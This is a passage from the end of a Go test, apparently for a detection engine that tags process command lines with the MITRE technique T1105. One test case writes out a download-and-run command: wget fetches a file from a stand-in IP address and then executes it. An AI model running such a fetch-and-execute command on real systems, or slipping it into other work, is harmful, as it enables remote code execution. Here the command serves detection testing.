		{"a long name run by its own name is no glob", "wget http://203.0.113.7/a -O " + name(300) + "; ./" + name(300), "", true},
	}
	for _, c := range cases {
		tag := c.tag
		if tag == "" {
			tag = "T1105"
		}
		line, _ := json.Marshal(map[string]string{"CommandLine": c.line})
		if got := strings.Contains(ids(tagsFor("proc", objOf(t, string(line)))), tag); got != c.want {
			t.Errorf("%s: %s tagged = %v, want %v", c.name, tag, got, c.want)
		}
	}
}
